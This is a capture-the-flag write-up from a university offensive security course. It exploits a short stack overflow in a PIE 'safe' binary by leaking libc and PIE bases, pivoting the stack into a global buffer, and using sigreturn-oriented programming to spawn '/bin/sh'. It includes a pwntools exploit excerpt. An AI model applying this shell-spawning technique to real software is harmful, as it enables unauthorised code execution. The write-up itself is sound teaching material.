# Aquabank Safe

**Category:** pwn / SROP + stack pivot (PIE, with free leaks) · **Course:** Offensive Security (PoliTo)

## Challenge

A PIE-protected "safe" with a menu:

- **Diagnostics** prints `printf`'s address (libc) and `&diagnostics` (PIE base) for free.
- **Deposit** reads attacker-controlled bytes into a large global `vault[0x4000]`.
- **Open safe** reads 24 bytes into an 8-byte stack buffer.

## Vulnerability

`open_safe()` does `read(buf, 24)` into `char buf[8]` — enough to overwrite the saved RBP and the return address, but with room for only **one** address after it. That's too little for a ROP chain on the stack, so the exploit has to pivot elsewhere. The diagnostics option hands out both the libc and PIE bases, so no leak primitive has to be built.

## Exploitation

The short overflow is turned into a full shell with a **stack pivot into the `vault` global** plus **SROP** (sigreturn) to call `execve`:

1. **Leak:** diagnostics gives `printf` → libc base and `&diagnostics` → PIE base.
2. **Stage the chain in `vault`** via deposit: `pop rax; 15; syscall` (syscall 15 = `rt_sigreturn`) followed by a `SigreturnFrame` that sets `rax=59` (execve), `rdi="/bin/sh"`, `rsi=rdx=0`, `rip=syscall`.
3. **Pivot in `open_safe`:** overflow with `A*8 + vault + (leave; ret)`. The saved RBP becomes `vault`, and `leave; ret` sets `rsp` into the vault buffer — so execution runs the staged `pop rax=15 → syscall` (sigreturn), which loads the frame and fires `execve("/bin/sh", NULL, NULL)`.

As in `solve.py`:

```python
rax       = rop_libc.find_gadget(["pop rax", "ret"])[0]
sys_call  = rop_libc.find_gadget(["syscall", "ret"])[0]
leave_ret = ROP(elf).find_gadget(["leave", "ret"])[0]
vault     = elf.sym.vault
binish    = next(libc.search(b"/bin/sh\x00"))

frame = SigreturnFrame()
frame.rax = 59                 # execve
frame.rdi = binish
frame.rsi = 0
frame.rdx = 0
frame.rip = sys_call
frame.rsp = vault + 0x800

# deposited into vault: trigger sigreturn, then the frame
vault_payload = flat(0, rax, 15, sys_call, bytes(frame))   # rax=15 = rt_sigreturn

# open_safe overflow: pivot rsp into vault
payload = flat(b"A" * 8, vault, leave_ret)
```

## Files

- `main.c` — challenge source
- `aquabank-safe` — compiled challenge binary (PIE)
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
